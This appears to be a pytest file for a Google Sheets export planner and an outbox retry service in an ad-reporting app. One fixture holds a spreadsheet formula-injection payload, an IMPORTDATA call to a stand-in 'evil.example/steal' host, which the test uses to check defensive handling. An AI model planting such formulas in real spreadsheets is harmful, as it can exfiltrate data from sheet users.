from datetime import date
from decimal import Decimal
import uuid

import pytest
from sqlalchemy.orm import sessionmaker

from app.core.database import Base, create_db_engine
from app.db.models import OutboxEvent, OutboxStatus
from app.db.outbox import TransactionalOutboxService
from app.modules.exporters.google_sheets.planner import (
    ColumnMappingSpec,
    OutgoingSheetRow,
    SpreadsheetCellLimitExceededError,
    build_column_formatting_requests,
    build_sheet_export_plan,
    make_internal_row_key,
)


def _sample_mappings() -> list[ColumnMappingSpec]:
    return [
        ColumnMappingSpec("report_date", "Date", 1, "ISO_DATE"),
        ColumnMappingSpec("external_campaign_id", "Campaign ID", 2, "TEXT"),
        ColumnMappingSpec("campaign_name", "Campaign Name", 3, "TEXT"),
        ColumnMappingSpec("spend", "Spend", 4, "CURRENCY"),
    ]


def test_sheets_planner_coalesces_updates_handles_duplicates_and_prevents_formula_injection() -> None:
    g1 = "1" * 64
    g2 = "2" * 64
    g3 = "3" * 64
    g4 = "4" * 64

    k1 = make_internal_row_key(g1)
    k2 = make_internal_row_key(g2)
    k3 = make_internal_row_key(g3)

    # Simulate existing sheet Column A (starting at Row 2):
    # Row 2: k1
    # Row 3: k2
    # Row 4: unmanaged user blank/notes row
    # Row 5: k2 AGAIN (user manually copy-pasted Row 3!)
    # Row 6: k3 (unchanged values)
    existing_col_a = [[k1], [k2], [""], [k2], [k3]]
    existing_snapshots = {
        6: [k3, "2026-11-30", "120210948576120003", "Stable Campaign", 25.0],
    }

    outgoing = [
        OutgoingSheetRow(
            grain_hash=g1,
            values_by_field={
                "report_date": date(2026, 11, 28),
                "external_campaign_id": "120210948576120001",
                "campaign_name": '=IMPORTDATA("https://evil.example/steal")',
                "spend": Decimal("110.25"),
            },
        ),
        OutgoingSheetRow(
            grain_hash=g2,
            values_by_field={
                "report_date": date(2026, 11, 29),
                "external_campaign_id": "120210948576120002",
                "campaign_name": "Renamed Campaign — Still Matches _fliphq_row_key!",
                "spend": Decimal("240.00"),
            },
        ),
        OutgoingSheetRow(
            grain_hash=g3,
            values_by_field={
                "report_date": date(2026, 11, 30),
                "external_campaign_id": "120210948576120003",
                "campaign_name": "Stable Campaign",
                "spend": Decimal("25.00"),
            },
        ),
        OutgoingSheetRow(
            grain_hash=g4,
            values_by_field={
                "report_date": date(2026, 12, 1),
                "external_campaign_id": "120210948576120004",
                "campaign_name": "Brand New Day Campaign",
                "spend": Decimal("75.50"),
            },
        ),
    ]

    plan = build_sheet_export_plan(
        worksheet_name="Campaign_Daily",
        write_mode="UPSERT",
        mappings=_sample_mappings(),
        outgoing_rows=outgoing,
        existing_col_a_from_row_2=existing_col_a,
        existing_row_snapshots=existing_snapshots,
        existing_workbook_cells=50_000,
    )

    assert plan.header_row == ["_fliphq_row_key", "Date", "Campaign ID", "Campaign Name", "Spend"]
    assert plan.rows_source_total == 4
    assert plan.rows_unchanged_skipped == 1  # k3 skipped
    assert plan.rows_updated == 2  # k1 (row 2) and k2 (row 3 — first occurrence)
    assert plan.rows_appended == 1  # g4
    assert plan.duplicate_keys_warned == 1
    assert plan.duplicate_key_details == {k2: [5]}

    # Rows 2 and 3 are adjacent -> coalesced into a SINGLE bounded range A2:E3 (leaving Col F+ untouched!)
    update_batches = [b for b in plan.batches if b.operation == "UPDATE"]
    append_batches = [b for b in plan.batches if b.operation == "APPEND"]
    assert len(update_batches) == 1
    assert update_batches[0].target_range == "'Campaign_Daily'!A2:E3"
    # Formula-like campaign name is passed as plain string for RAW mode, large ID stays string, spend is float
    assert update_batches[0].values[0][2] == "120210948576120001"
    assert update_batches[0].values[0][3] == '=IMPORTDATA("https://evil.example/steal")'
    assert update_batches[0].values[0][4] == 110.25

    assert len(append_batches) == 1
    assert len(append_batches[0].values) == 1


def test_sheets_planner_blocks_writes_exceeding_9_5m_cell_ceiling() -> None:
    with pytest.raises(SpreadsheetCellLimitExceededError):
        build_sheet_export_plan(
            worksheet_name="Huge_Sheet",
            write_mode="APPEND",
            mappings=_sample_mappings(),
            outgoing_rows=[
                OutgoingSheetRow(grain_hash="a" * 64, values_by_field={"spend": Decimal("1")})
            ],
            existing_col_a_from_row_2=[],
            existing_workbook_cells=9_500_000,
        )


def test_separate_formatting_requests_hide_key_column_and_format_typed_columns() -> None:
    reqs = build_column_formatting_requests(
        worksheet_gid=42,
        mappings=_sample_mappings(),
        hide_internal_key_column=True,
    )
    assert reqs[0]["updateDimensionProperties"]["properties"]["hiddenByUser"] is True
    currency_req = reqs[-1]["repeatCell"]
    assert currency_req["range"]["startColumnIndex"] == 4
    assert currency_req["cell"]["userEnteredFormat"]["numberFormat"]["type"] == "CURRENCY"


def test_transactional_outbox_publishes_and_backs_off_on_broker_error() -> None:
    engine = create_db_engine("sqlite:///:memory:")
    Base.metadata.create_all(engine)
    factory = sessionmaker(bind=engine, expire_on_commit=False)

    published: list[tuple[str, str]] = []

    class FlakyPublisher:
        def __init__(self) -> None:
            self.should_fail = True

        def publish_task(self, topic: str, payload: dict, idempotency_key: str) -> None:
            if self.should_fail:
                raise ConnectionError("Redis temporarily unreachable")
            published.append((topic, idempotency_key))

    org_id = uuid.uuid4()
    with factory() as s:
        TransactionalOutboxService.enqueue_in_transaction(
            s,
            org_id=org_id,
            topic="export.dispatch",
            aggregate_type="export_run",
            aggregate_id="exp_001",
            idempotency_key="export:exp_001",
            payload={"export_run_id": "exp_001"},
        )
        s.commit()

    flaky = FlakyPublisher()

    # First relay attempt: broker is down -> stays PENDING with recorded error & incremented attempts
    with factory() as s:
        count = TransactionalOutboxService.relay_pending_batch(s, flaky)
        s.commit()
        assert count == 0

    with factory() as s:
        ev = s.query(OutboxEvent).one()
        assert ev.status == OutboxStatus.PENDING.value
        assert ev.attempts == 1
        assert "Redis temporarily unreachable" in (ev.last_error or "")
        # Fast-forward available_at to simulate backoff elapsed
        ev.available_at = ev.created_at
        s.commit()

    # Second relay attempt: broker recovers -> transitions to PUBLISHED
    flaky.should_fail = False
    with factory() as s:
        count = TransactionalOutboxService.relay_pending_batch(s, flaky)
        s.commit()
        assert count == 1

    assert published == [("export.dispatch", "export:exp_001")]
